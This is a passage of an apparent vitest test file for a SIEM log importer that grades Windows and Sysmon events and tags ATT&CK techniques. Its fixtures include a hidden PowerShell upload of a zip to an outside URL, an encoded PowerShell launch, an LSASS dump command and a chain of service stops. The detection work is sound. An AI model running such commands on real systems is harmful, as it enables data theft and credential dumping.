import { describe, it, expect, afterEach } from "vitest";
import { expectLinearScan } from "../helpers/growth.js";
import { isTrustedSystemImage } from "../../src/analysis/winProcessBaseline.js";
import { canonicalConformanceIssues } from "../../src/analysis/canonicalEvent.js";
import {
  parseSiemExport,
  extractRecords,
  isSuspiciousCmd,
  cleanIp,
  textIocs,
  mergeRowIocs,
  resolveExtractedFrom,
  maxEventsDefault,
  logonRisk,
  aggregateEvents,
  type SiemIoc,
  type MappedEvent,
  type SiemEvent,
} from "../../src/analysis/siemImport.js";

// ── Representative Windows Event Log records (Elastic _source shape) ─────────────
const LOGON_4624 = {
  "@timestamp": "2017-03-20T06:33:40.262Z",
  log_name: "Security",
  source_name: "Microsoft-Windows-Security-Auditing",
  computer_name: "WINDMILLDC.windmill.local",
  event_id: 4624,
  level: "Information",
  event_data: {
    TargetUserName: "martin",
    TargetDomainName: "WINDMILL",
    LogonType: "3",
    IpAddress: "::ffff:10.10.200.11",
  },
};
const FAILED_4625 = {
  "@timestamp": "2017-03-20T06:40:00.000Z",
  log_name: "Security",
  computer_name: "WINDMILLDC",
  event_id: 4625,
  level: "Information",
  event_data: {
    TargetUserName: "admin",
    TargetDomainName: "WINDMILL",
    LogonType: "3",
    IpAddress: "10.10.200.50",
    Status: "0xc000006d",
  },
};
const SVC_7045 = {
  "@timestamp": "2017-03-20T10:00:00.000Z",
  log_name: "System",
  computer_name: "WINDMILLDC",
  event_id: 7045,
  level: "Information",
  event_data: { ServiceName: "EvilSvc", ServiceFileName: "C:\\Windows\\Temp\\evil.exe" },
};
const SYSMON_PROC = {
  "@timestamp": "2017-03-20T09:46:58.001Z",
  log_name: "Microsoft-Windows-Sysmon/Operational",
  computer_name: "WINDMILLDC.windmill.local",
  event_id: 1,
  level: "Information",
  event_data: {
    UtcTime: "2017-03-20 09:46:58.000",
    Image: "C:\\Windows\\System32\\taskeng.exe",
    CommandLine: "taskeng.exe {GUID}",
    ParentImage: "C:\\Windows\\System32\\svchost.exe",
    ParentCommandLine: "svchost.exe -k netsvcs",
    User: "NT AUTHORITY\\SYSTEM",
    Hashes:
      "SHA1=6F6959BB113BACAF9D8336BA73F555D97A140085,MD5=7474098E40072B5C6C5D16B562AE81FF,SHA256=425A1A21A4DBC212C3C3DB5F8FECDD6235E7E7FE2FCFCE3AFFE3F9F80AA24A92,IMPHASH=C3B5EB32FB406506B162083DDB9FF480",
  },
};

function elastic(...sources: object[]): string {
  return JSON.stringify({ data: sources.map((s) => ({ _index: "win-2017", _type: "winevtx", _source: s })) });
}

// 4624 fixtures for the logon-type risk overlay.
const logon4624 = (logonType: string, ip: string, user = "svc") => ({
  "@timestamp": "2017-03-20T07:00:00.000Z",
  log_name: "Security",
  computer_name: "WINDMILLDC",
  event_id: 4624,
  level: "Information",
  event_data: { TargetUserName: user, TargetDomainName: "WINDMILL", LogonType: logonType, IpAddress: ip },
});

describe("logonRisk — logon-type grading", () => {
  it("decodes the type name and leaves an ordinary internal network logon ungraded", () => {
    const r = logonRisk(3, "10.10.200.11");
    expect(r.typeName).toBe("Network");
    expect(r.severity).toBeUndefined();
    expect(r.mitre).toEqual([]);
  });

  it("grades external RDP (type 10 from a public IP) Medium with T1021.001", () => {
    const r = logonRisk(10, "203.0.113.9");
    expect(r.typeName).toBe("RemoteInteractive/RDP");
    expect(r.severity).toBe("Medium");
    expect(r.mitre).toContain("T1021.001");
  });

  it("tags internal RDP with T1021.001 but does not escalate severity", () => {
    const r = logonRisk(10, "10.0.0.5");
    expect(r.mitre).toContain("T1021.001");
    expect(r.severity).toBeUndefined();
  });

  it("grades an internet-facing network logon (type 3, public IP) Medium T1078", () => {
    expect(logonRisk(3, "203.0.113.9")).toMatchObject({ severity: "Medium", mitre: ["T1078"] });
  });

  it("grades NetworkCleartext (8) and NewCredentials (9) Medium", () => {
    expect(logonRisk(8, "")).toMatchObject({ severity: "Medium", mitre: ["T1078"] });
    expect(logonRisk(9, "")).toMatchObject({ severity: "Medium", mitre: ["T1550.002"] });
  });

  // Pins isPublicIpv4's IPv4-shape requirement (TC2-1): "public" must mean "IPv4-shaped AND not
  // internal", never a plain !isInternalIpv4 — that "simplification" would grade every blank-source
  // 4624 (IpAddress "-" is routine for local/service logons; cleanIp maps it to "") and every
  // routable-IPv6 source as an internet-facing logon, flooding the forensic timeline with false
  // Medium/T1078 external-access findings.
  it("keeps a blank source internal — a type-3 logon with no IP is not external", () => {
    expect(logonRisk(3, "").severity).toBeUndefined();
    expect(logonRisk(3, "").mitre).toEqual([]);
  });

  it("keeps a routable IPv6 source internal — non-IPv4-shaped never counts as public", () => {
    expect(logonRisk(3, "2001:db8::5").severity).toBeUndefined();
    expect(logonRisk(3, "2001:db8::5").mitre).toEqual([]);
    const rdp = logonRisk(10, "2001:db8::5");
    expect(rdp.typeName).toBe("RemoteInteractive/RDP");
    expect(rdp.severity).toBeUndefined();
  });
});

describe("mapWindows — 4624 logon-type overlay end to end", () => {
  it("escalates an external RDP 4624 to Medium and names the type in the description", () => {
    const r = parseSiemExport(elastic(logon4624("10", "203.0.113.9", "administrator")));
    const e = r.events[0];
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1021.001");
    expect(e.description).toMatch(/RemoteInteractive\/RDP from 203\.0\.113\.9/);
  });

  it("keeps an ordinary internal network 4624 at Low with no technique", () => {
    const r = parseSiemExport(elastic(logon4624("3", "::ffff:10.10.200.11")));
    const e = r.events[0];
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).toEqual([]);
    expect(e.description).toMatch(/Network from 10\.10\.200\.11/);
  });

  it("keeps a blank-source ('-') network 4624 at Low with no technique (TC2-1)", () => {
    const r = parseSiemExport(elastic(logon4624("3", "-")));
    const e = r.events[0];
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).toEqual([]);
  });
});

describe("extractRecords — container unwrapping", () => {
  it("unwraps the Elastic/Kibana { data: [{ _source }] } envelope", () => {
    const { records, format } = extractRecords(elastic(LOGON_4624, FAILED_4625));
    expect(format).toBe("elastic-data");
    expect(records).toHaveLength(2);
    expect(records[0].event_id).toBe(4624);
  });
  it("unwraps an Elasticsearch { hits: { hits: [{ _source }] } } response", () => {
    const text = JSON.stringify({ hits: { hits: [{ _source: LOGON_4624 }] } });
    const { records, format } = extractRecords(text);
    expect(format).toBe("elastic-hits");
    expect(records[0].event_id).toBe(4624);
  });
  it("reads a plain JSON array", () => {
    const { records, format } = extractRecords(JSON.stringify([LOGON_4624, SVC_7045]));
    expect(format).toBe("array");
    expect(records).toHaveLength(2);
  });
  it("reads NDJSON (one object per line, _source-wrapped)", () => {
    const text = [JSON.stringify({ _source: LOGON_4624 }), JSON.stringify({ _source: FAILED_4625 })].join(
      "\n",
    );
    const { records, format } = extractRecords(text);
    expect(format).toBe("ndjson");
    expect(records).toHaveLength(2);
  });
  it("reads a { events: [...] } envelope", () => {
    const { records, format } = extractRecords(JSON.stringify({ events: [LOGON_4624] }));
    expect(format).toBe("events:events");
    expect(records).toHaveLength(1);
  });
  it("reads concatenated pretty-printed objects (Hayabusa json-timeline default — no array/commas)", () => {
    const text = `${JSON.stringify(LOGON_4624, null, 2)}\n${JSON.stringify(SVC_7045, null, 2)}\n`;
    const { records, format } = extractRecords(text);
    expect(format).toBe("concatenated-json");
    expect(records).toHaveLength(2);
    expect(records[0].event_id).toBe(4624);
  });
  it("does not misparse braces inside string values", () => {
    const rec = { msg: "value with } and { braces", event_id: 1 };
    const { records } = extractRecords(`${JSON.stringify(rec, null, 2)}\n${JSON.stringify(rec, null, 2)}`);
    expect(records).toHaveLength(2);
    expect(records[0].msg).toBe("value with } and { braces");
  });
});

describe("parseSiemExport — Windows Event Log mapping", () => {
  it("derives severity from the event type (4625→Medium, 7045→High, 4624→Low)", () => {
    const r = parseSiemExport(elastic(LOGON_4624, FAILED_4625, SVC_7045));
    const sev = Object.fromEntries(r.events.map((e) => [e.description.match(/EID (\d+)/)![1], e.severity]));
    expect(sev["4624"]).toBe("Low");
    expect(sev["4625"]).toBe("Medium");
    expect(sev["7045"]).toBe("High");
    // High sorts before Medium before Low.
    expect(r.events[0].description).toContain("7045");
  });

  it("reads the artifact's own time (Sysmon UtcTime / @timestamp), never the import time", () => {
    const r = parseSiemExport(elastic(SYSMON_PROC));
    expect(r.events[0].timestamp).toBe("2017-03-20T09:46:58.000Z"); // UtcTime, normalized to ISO Z
  });

  it("extracts IOCs: IP (unwrapping ::ffff:), SHA256 from the Sysmon Hashes string, process", () => {
    const r = parseSiemExport(elastic(LOGON_4624, SYSMON_PROC));
    const vals = r.iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("ip:10.10.200.11"); // ::ffff: prefix stripped
    expect(vals).toContain("hash:425a1a21a4dbc212c3c3db5f8fecdd6235e7e7fe2fcfce3affe3f9f80aa24a92");
    expect(vals).toContain("process:taskeng.exe");
  });

  it("scrapes URL / domain indicators embedded in a process command line (exfil / C2)", () => {
    const EXFIL = {
      "@timestamp": "2024-03-12T17:00:21.000Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "FS-01.meridiancpa.com",
      event_id: 1,
      level: "Information",
      event_data: {
        UtcTime: "2024-03-12 17:00:21.000",
        Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        CommandLine:
          "powershell.exe -nop -w hidden -c Invoke-RestMethod -Uri https://mft.brightparcel.io/u/inbox -Method Put -InFile C:\\Windows\\Temp\\rb-0312.zip",
        User: "MERIDIANCPA\\kevin.obrien",
      },
    };
    const r = parseSiemExport(elastic(EXFIL));
    const vals = r.iocs.map((i) => `${i.type}:${i.value}`);
    expect(vals).toContain("url:https://mft.brightparcel.io/u/inbox"); // exfil URL now promoted to an IOC
    expect(vals).toContain("domain:mft.brightparcel.io"); // …and its domain
  });

  it("carries the host as the affected asset and renders DOMAIN\\user for the asset graph", () => {
    const r = parseSiemExport(elastic(LOGON_4624));
    expect(r.events[0].asset).toBe("WINDMILLDC.windmill.local");
    expect(r.events[0].description).toContain("WINDMILL\\martin");
  });

  it("records the parent's own command line in the event envelope (#3598: an IIS app pool lives there)", () => {
    const e = parseSiemExport(elastic(SYSMON_PROC)).events[0];
    expect(e.canonical?.process?.parent).toMatchObject({
      name: "svchost.exe",
      executable: "C:\\Windows\\System32\\svchost.exe",
      commandLine: "svchost.exe -k netsvcs",
    });
  });

  it("sets sha256 + processName/parentName on Sysmon process-create events", () => {
    const r = parseSiemExport(elastic(SYSMON_PROC));
    const e = r.events[0];
    expect(e.sha256).toBe("425a1a21a4dbc212c3c3db5f8fecdd6235e7e7fe2fcfce3affe3f9f80aa24a92");
    expect(e.processName).toBe("taskeng.exe");
    expect(e.parentName).toBe("svchost.exe");
    // Field separator convention: fields are joined by " - " (never "|"), and ParentCommandLine
    // is part of the standard subject fields.
    expect(e.description).toContain("CommandLine=taskeng.exe {GUID}");
    expect(e.description).toContain("ParentCommandLine=svchost.exe -k netsvcs");
    expect(e.description).toContain(" - ");
    expect(e.description).not.toContain("|");
  });

  it("bumps a LOLBin / suspicious command-line process-create above the benign Low", () => {
    const susp = {
      "@timestamp": "2017-03-20T10:01:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 1,
      event_data: {
        Image: "C:\\Windows\\System32\\powershell.exe",
        CommandLine: "powershell -nop -w hidden -enc SQBFAFgA",
        ParentImage: "C:\\Office\\winword.exe",
      },
    };
    const r = parseSiemExport(elastic(susp));
    expect(["Medium", "High"]).toContain(r.events[0].severity);
  });

  it("keeps the grade of a process-create whose command line is a long chain of service stops (#4227)", () => {
    // 8,191 characters is the longest line cmd.exe takes.
    const last = '& net stop "VeeamBackupSvc" /y';
    const chain = `cmd.exe /c ${'net stop "SvcA1" /y & '.repeat(400)}`.slice(0, 8_191 - last.length) + last;
    const stops = {
      "@timestamp": "2024-03-20T10:01:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 1,
      event_data: { Image: "C:\\Windows\\System32\\cmd.exe", CommandLine: chain },
    };
    expect(chain).toHaveLength(8_191);
    expect(parseSiemExport(elastic(stops)).events[0].severity).toBe("Medium");
  });

  it("downgrades benign CreateRemoteThread (Sysmon EID 8) from csrss/wininit to Low", () => {
    const benign = {
      "@timestamp": "2017-03-20T11:14:13Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 8,
      event_data: {
        SourceImage: "C:\\Windows\\System32\\csrss.exe",
        TargetImage: "C:\\Windows\\System32\\svchost.exe",
      },
    };
    const evil = {
      "@timestamp": "2017-03-20T11:15:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 8,
      event_data: { SourceImage: "C:\\Temp\\loader.exe", TargetImage: "C:\\Windows\\System32\\explorer.exe" },
    };
    const r = parseSiemExport(elastic(benign, evil));
    const byTarget = Object.fromEntries(
      r.events.map((e) => [e.description.match(/TargetImage=\S+\\(\S+)/)![1], e.severity]),
    );
    expect(byTarget["svchost.exe"]).toBe("Low"); // csrss source → benign
    expect(byTarget["explorer.exe"]).toBe("High"); // unknown source → still flagged
  });

  it("downgrades benign Defender CreateRemoteThread (EID 8) to Low and drops T1055, but flags a masquerade", () => {
    const defender = {
      "@timestamp": "2024-03-18T11:00:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 8,
      event_data: {
        SourceImage: "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe",
        TargetImage: "C:\\Windows\\explorer.exe",
      },
    };
    const masq = {
      "@timestamp": "2024-03-18T11:01:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 8,
      event_data: { SourceImage: "C:\\Users\\Public\\svchost.exe", TargetImage: "C:\\Windows\\explorer.exe" },
    };
    const r = parseSiemExport(elastic(defender, masq));
    const def = r.events.find((e) => e.description.includes("MsMpEng.exe"))!;
    const mq = r.events.find((e) => e.description.includes("Public\\svchost.exe"))!;
    expect(def.severity).toBe("Low");
    expect(def.mitreTechniques).not.toContain("T1055");
    expect(mq.severity).toBe("High"); // masqueraded name from \Users\Public\
    expect(mq.mitreTechniques).toContain("T1055");
  });

  it("flags LSASS process-access (Sysmon EID 10) as High with credential-dumping MITRE", () => {
    const lsass = {
      "@timestamp": "2017-03-20T10:02:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 10,
      event_data: {
        SourceImage: "C:\\Temp\\mim.exe",
        TargetImage: "C:\\Windows\\System32\\lsass.exe",
        GrantedAccess: "0x1410",
      },
    };
    const r = parseSiemExport(elastic(lsass));
    expect(r.events[0].severity).toBe("High");
    expect(r.events[0].mitreTechniques).toContain("T1003.001");
  });

  it("downgrades benign LSASS access from Defender / core-OS processes to Low — #198", () => {
    const defender = {
      "@timestamp": "2024-03-18T10:00:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 10,
      event_data: {
        SourceImage: "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.2\\MsMpEng.exe",
        TargetImage: "C:\\Windows\\System32\\lsass.exe",
        GrantedAccess: "0x1410",
      },
    };
    const svchost = {
      "@timestamp": "2024-03-18T10:01:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 10,
      event_data: {
        SourceImage: "C:\\Windows\\System32\\svchost.exe",
        TargetImage: "C:\\Windows\\System32\\lsass.exe",
        GrantedAccess: "0x1010",
      },
    };
    const r = parseSiemExport(elastic(defender, svchost));
    for (const e of r.events) {
      expect(e.severity).toBe("Low");
      expect(e.mitreTechniques).not.toContain("T1003.001");
      // ...and NOT the parent technique either. Sysmon EID 10 carries T1003 from the event table
      // before this branch runs, so downgrading the severity alone left every Defender LSASS scan
      // in the forensic timeline (Low is at the floor) tagged as credential access — feeding ATT&CK
      // coverage and synthesis the exact claim the downgrade exists to withdraw. The sibling EID 8
      // branch already splices T1055 out for the same reason.
      expect(e.mitreTechniques).not.toContain("T1003");
    }
  });

  it("still flags a MASQUERADED benign name running LSASS access from a suspicious path as High — #198", () => {
    const masq = {
      "@timestamp": "2024-03-18T10:02:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 10,
      event_data: {
        SourceImage: "C:\\Users\\Public\\svchost.exe",
        TargetImage: "C:\\Windows\\System32\\lsass.exe",
        GrantedAccess: "0x1410",
      },
    };
    const r = parseSiemExport(elastic(masq));
    expect(r.events[0].severity).toBe("High");
    expect(r.events[0].mitreTechniques).toContain("T1003.001");
  });

  it("flags a system NAME running from a non-system path, even one SUSP_PATH does not list", () => {
    // C:\Windows\ is neither System32 nor a staging directory, so the name alone used to carry the
    // whole downgrade — the classic DLL-hijack / side-loading drop.
    const hijack = {
      "@timestamp": "2024-03-18T10:03:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 10,
      event_data: {
        SourceImage: "C:\\Windows\\svchost.exe",
        TargetImage: "C:\\Windows\\System32\\lsass.exe",
        GrantedAccess: "0x1410",
      },
    };
    const r = parseSiemExport(elastic(hijack));
    expect(r.events[0].severity).toBe("High");
    expect(r.events[0].mitreTechniques).toContain("T1003.001");
  });

  it("still downgrades a benign accessor whose feed normalized the path separator", () => {
    const slashes = {
      "@timestamp": "2024-03-18T10:05:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 10,
      event_data: {
        SourceImage: "C:/Windows/System32/svchost.exe",
        TargetImage: "C:/Windows/System32/lsass.exe",
        GrantedAccess: "0x1010",
      },
    };
    const r = parseSiemExport(elastic(slashes));
    expect(r.events[0].severity).toBe("Low");
    expect(r.events[0].mitreTechniques).not.toContain("T1003.001");
  });

  it("still downgrades a benign accessor a feed reported by basename only", () => {
    const bare = {
      "@timestamp": "2024-03-18T10:04:00Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS1",
      event_id: 10,
      event_data: {
        SourceImage: "MsMpEng.exe",
        TargetImage: "C:\\Windows\\System32\\lsass.exe",
        GrantedAccess: "0x1010",
      },
    };
    const r = parseSiemExport(elastic(bare));
    expect(r.events[0].severity).toBe("Low");
  });

  it("grades a renamed LSASS dumper (by argument) as High — #199", () => {
    const dump = {
      "@timestamp": "2024-03-18T15:24:38Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS-DEV-01",
      event_id: 1,
      event_data: {
        Image: "C:\\Windows\\Temp\\wdi-svc.exe",
        CommandLine: "wdi-svc.exe -p lsass -o C:\\Windows\\Temp\\lsa.dmp",
        ParentImage: "C:\\Windows\\explorer.exe",
      },
    };
    const r = parseSiemExport(elastic(dump));
    expect(r.events[0].severity).toBe("High");
    expect(r.events[0].mitreTechniques).toContain("T1003");
  });

  it("bumps execution from a user-writable path (AppData) above benign Low — #199", () => {
    const dropper = {
      "@timestamp": "2024-03-18T14:17:07Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS-DEV-01",
      event_id: 1,
      event_data: {
        Image: "C:\\Users\\marcus.chen\\AppData\\Roaming\\Microsoft\\Libs\\brsvc.exe",
        CommandLine: "brsvc.exe --svc",
        ParentImage: "C:\\Users\\marcus.chen\\Downloads\\BrowserPlugin_v3.1.exe",
      },
    };
    const r = parseSiemExport(elastic(dropper));
    expect(r.events[0].severity).toBe("Medium");
  });

  it("does NOT over-grade a benign system-path recon command — #199", () => {
    const recon = {
      "@timestamp": "2024-03-18T14:24:38Z",
      log_name: "Microsoft-Windows-Sysmon/Operational",
      computer_name: "WS-DEV-01",
      event_id: 1,
      event_data: {
        Image: "C:\\Windows\\System32\\whoami.exe",
        CommandLine: "whoami /all",
        ParentImage: "C:\\Windows\\System32\\cmd.exe",
      },
    };
    const r = parseSiemExport(elastic(recon));
    expect(["Info", "Low"]).toContain(r.events[0].severity);
  });
});

describe("parseSiemExport — Kerberoasting / AS-REP roasting (RC4 ticket verdict)", () => {
  const roast4769 = (service: string, enc: string) => ({
    "@timestamp": "2024-05-01T12:00:00Z",
    log_name: "Security",
    computer_name: "DC01.corp.local",
    event_id: 4769,
    level: "Information",
    event_data: {
      TargetUserName: "attacker@CORP.LOCAL",
      ServiceName: service,
      TicketEncryptionType: enc,
      TicketOptions: "0x40810000",
      Status: "0x0",
      IpAddress: "10.0.0.66",
    },
  });

  it("grades an RC4 (0x17) TGS-REQ for a user service account as Medium T1558.003", () => {
    const r = parseSiemExport(elastic(roast4769("MSSQLSvc/db01.corp.local:1433", "0x17")));
    expect(r.events[0].severity).toBe("Medium");
    expect(r.events[0].mitreTechniques).toContain("T1558.003");
  });

  it("leaves RC4 TGS-REQ for a MACHINE account (name$) as Low with no roasting tag", () => {
    const r = parseSiemExport(elastic(roast4769("DC01$", "0x17")));
    expect(r.events[0].severity).toBe("Low");
    expect(r.events[0].mitreTechniques).not.toContain("T1558.003");
  });

  it("leaves an AES (0x12) TGS-REQ for a user service account as Low (not the RC4 tell)", () => {
    const r = parseSiemExport(elastic(roast4769("MSSQLSvc/db01.corp.local:1433", "0x12")));
    expect(r.events[0].severity).toBe("Low");
    expect(r.events[0].mitreTechniques).not.toContain("T1558.003");
  });

  it("grades an RC4 AS-REQ with pre-auth disabled (PreAuthType 0) as Medium T1558.004", () => {
    const asrep = {
      "@timestamp": "2024-05-01T12:05:00Z",
      log_name: "Security",
      computer_name: "DC01.corp.local",
      event_id: 4768,
      level: "Information",
      event_data: {
        TargetUserName: "svc_legacy",
        TargetDomainName: "CORP",
        TicketEncryptionType: "0x17",
        PreAuthType: "0",
        IpAddress: "10.0.0.66",
      },
    };
    const r = parseSiemExport(elastic(asrep));
    expect(r.events[0].severity).toBe("Medium");
    expect(r.events[0].mitreTechniques).toContain("T1558.004");
  });

  it("leaves a normal RC4 AS-REQ (PreAuthType 2) as Low — RC4 on a real logon is too common to flag", () => {
    const normal = {
      "@timestamp": "2024-05-01T12:06:00Z",
      log_name: "Security",
      computer_name: "DC01.corp.local",
      event_id: 4768,
      level: "Information",
      event_data: {
        TargetUserName: "alice",
        TargetDomainName: "CORP",
        TicketEncryptionType: "0x17",
        PreAuthType: "2",
        IpAddress: "10.0.0.20",
      },
    };
    const r = parseSiemExport(elastic(normal));
    expect(r.events[0].severity).toBe("Low");
    expect(r.events[0].mitreTechniques).not.toContain("T1558.004");
  });
});

describe("parseSiemExport — who acted (#930 item 6): typed roles on the canonical envelope", () => {
  it("4769 is a typed ticket-request: the requester acts, the service account is the object, enc type and outcome are read, the client address is the source", () => {
    const r = parseSiemExport(
      elastic({
        "@timestamp": "2024-05-01T12:00:00Z",
        log_name: "Security",
        computer_name: "DC01.corp.local",
        event_id: 4769,
        level: "Information",
        event_data: {
          TargetUserName: "attacker@CORP.LOCAL",
          TargetDomainName: "CORP.LOCAL",
          ServiceName: "svc_sql",
          TicketEncryptionType: "0x17",
          Status: "0x0",
          IpAddress: "::ffff:10.0.0.66",
        },
      }),
    );
    const c = r.events[0].canonical!;
    expect(c.event).toMatchObject({ category: "authentication", type: "ticket-request", outcome: "success" });
    expect(c.actor).toMatchObject({ kind: "account", name: "attacker@CORP.LOCAL" });
    expect(c.object).toEqual({ kind: "account", name: "svc_sql" });
    expect(c.authentication).toEqual({ protocol: "kerberos", mechanism: "0x17" });
    expect(c.network?.source?.address).toBe("10.0.0.66");
  });
  it("two Sysmon 1 rows that differ only by User stay two rows; the actor's provenance names EventData.User", () => {
    const r = parseSiemExport(
      elastic(SYSMON_PROC, {
        ...SYSMON_PROC,
        event_data: { ...SYSMON_PROC.event_data, User: "CORP\\svc_sql" },
      }),
    );
    expect(r.events).toHaveLength(2);
    expect(r.events.map((e) => e.canonical?.actor?.name)).toEqual(["NT AUTHORITY\\SYSTEM", "CORP\\svc_sql"]);
    expect(r.events[0].canonical?.fieldProvenance["actor.name"]?.rawFields).toEqual(["EventData.User"]);
  });
  it("Sysmon 1 carries its User as the acting account; 4648 carries the credential used as actor and the initiator as subject", () => {
    const r = parseSiemExport(elastic(SYSMON_PROC));
    expect(r.events[0].canonical?.actor).toEqual({
      kind: "account",
      name: "NT AUTHORITY\\SYSTEM",
      domain: "NT AUTHORITY",
    });
    const x = parseSiemExport(
      elastic({
        "@timestamp": "2024-05-01T12:00:00Z",
        log_name: "Security",
        computer_name: "WS01.corp.local",
        event_id: 4648,
        level: "Information",
        event_data: {
          SubjectDomainName: "CORP",
          SubjectUserName: "jdoe",
          SubjectUserSid: "S-1-5-21-1-2-3-1001",
          TargetDomainName: "CORP",
          TargetUserName: "svc_sql",
          TargetServerName: "FS01.corp.local",
        },
      }),
    );
    const c = x.events[0].canonical!;
    expect(c.event).toMatchObject({ category: "authentication", type: "explicit-credential-logon" });
    expect(c.actor).toEqual({ kind: "account", name: "CORP\\svc_sql", domain: "CORP" });
    expect(c.subject).toEqual({
      kind: "account",
      name: "CORP\\jdoe",
      domain: "CORP",
      id: "S-1-5-21-1-2-3-1001",
    });
  });
});

describe("parseSiemExport — object access (#930 item 7): typed rights, process, session on the envelope", () => {
  const sec = (event_id: number, event_data: Record<string, string>, ts = "2026-06-01T12:00:00Z") => ({
    "@timestamp": ts,
    log_name: "Security",
    computer_name: "FS01.corp.local",
    event_id,
    level: "Information",
    event_data,
  });
  it("4663: file / access with the object, the unsigned mask by bit, the accessing process (hex pid) and the logon id", () => {
    const r = parseSiemExport(
      elastic(
        sec(4663, {
          SubjectUserName: "jdoe",
          SubjectDomainName: "CORP",
          SubjectUserSid: "S-1-5-21-1-2-3-1001",
          SubjectLogonId: "0x3E7",
          ObjectType: "File",
          ObjectName: "C:\\Finance\\Board\\minutes.docx",
          HandleId: "0x1234",
          AccessMask: "0x1",
          ProcessId: "0x1a4",
          ProcessName: "C:\\Windows\\System32\\notepad.exe",
        }),
      ),
    );
    const c = r.events[0].canonical!;
    expect(c.event).toMatchObject({ category: "file", type: "access" });
    expect(c.file).toMatchObject({
      path: "C:\\Finance\\Board\\minutes.docx",
      access: {
        mask: "0x1",
        rights: ["ReadData/ListDirectory"],
        classes: ["read-or-listing"],
        objectType: "File",
        handleId: "0x1234",
      },
    });
    expect(c.process).toMatchObject({ pid: 420, executable: "C:\\Windows\\System32\\notepad.exe" });
    expect(c.authentication).toEqual({ sessionId: "0x3e7" });
    expect(c.actor).toMatchObject({ name: "CORP\\jdoe" });
    expect(c.account?.id).toBe("S-1-5-21-1-2-3-1001");
  });
  it("4656 is a handle request; 4660 an object-deleted by handle; 5145 a share object check with the local path; 4689 / 4634 are process end / logoff", () => {
    const r = parseSiemExport(
      elastic(
        sec(4656, {
          ObjectType: "File",
          ObjectName: "C:\\x.docx",
          AccessMask: "0x10000",
          HandleId: "0x1",
          ProcessId: "0x10",
          SubjectLogonId: "0x3e7",
        }),
        sec(4660, { HandleId: "0x1", ProcessId: "0x10", SubjectLogonId: "0x3e7" }),
        sec(5145, {
          ShareName: "\\\\*\\Finance",
          ShareLocalPath: "\\??\\C:\\Finance",
          RelativeTargetName: "Board\\minutes.docx",
          AccessMask: "0x120089",
          SubjectLogonId: "0x5",
        }),
        sec(4689, {
          ProcessId: "0x10",
          ProcessName: "C:\\Windows\\System32\\notepad.exe",
          SubjectLogonId: "0x3e7",
        }),
        sec(4634, { TargetLogonId: "0x3e7", TargetUserName: "jdoe", TargetDomainName: "CORP" }),
      ),
    );
    const by = (eid: number) => r.events.find((e) => e.description.includes(`(EID ${eid})`))!.canonical!;
    const types = [4656, 4660, 5145, 4689, 4634].map(
      (eid) => `${by(eid).event.category}/${by(eid).event.type}`,
    );
    expect(types).toEqual([
      "file/handle-request",
      "file/object-deleted",
      "network/share-object-check",
      "process/end",
      "authentication/logoff",
    ]);
    expect(by(4656).file?.access?.classes).toEqual(["delete"]);
    expect(by(4660).file?.access?.handleId).toBe("0x1");
    expect(by(5145).file?.path).toBe("C:\\Finance\\Board\\minutes.docx");
    expect(by(4689).process).toMatchObject({ pid: 16, executable: "C:\\Windows\\System32\\notepad.exe" });
    expect(by(4634).authentication?.sessionId).toBe("0x3e7");
  });
});

describe("parseSiemExport — Sysmon 5 keeps its image and GUID on the typed process end", () => {
  it("process / end with pid, executable and id", () => {
    const r = parseSiemExport(
      elastic({
        ...SYSMON_PROC,
        event_id: 5,
        event_data: {
          UtcTime: "2017-03-20 09:47:00.000",
          ProcessGuid: "{11111111-2222-3333-4444-555555555555}",
          ProcessId: "420",
          Image: "C:\\Windows\\System32\\taskeng.exe",
        },
      }),
    );
    expect(r.events[0].canonical?.event).toMatchObject({ category: "process", type: "end" });
    expect(r.events[0].canonical?.process).toMatchObject({
      pid: 420,
      executable: "C:\\Windows\\System32\\taskeng.exe",
      id: "11111111-2222-3333-4444-555555555555",
    });
  });
});

describe('cleanIp — IPv6 shape validation (not just "contains a colon")', () => {
  it("rejects a free-text blob that merely contains colons as a bogus IPv6 IOC", () => {
    // A real observed case: a PowerShell cmdletization proxy-function dump (Get/Set-NetIPAddress
    // source) reached a field whose key loosely matched /ip|addr/i, and the old "v.includes(':')"
    // check accepted the WHOLE multi-KB blob as a "valid" IPv6 address.
    const blob =
      "$__cmdletization_methodInvocationInfo = [Microsoft.PowerShell.Cmdletization.MethodInvocationInfo]::new('cim:ModifyInstance', $__cmdletization_methodParameters, $__cmdletization_returnValue)";
    expect(cleanIp(blob)).toBe("");
  });
  it("rejects other colon-bearing non-IP text (timestamps, ratios, URLs sans scheme)", () => {
    expect(cleanIp("14:32:10")).toBe("");
    expect(cleanIp("ratio: 3:2:1")).toBe("");
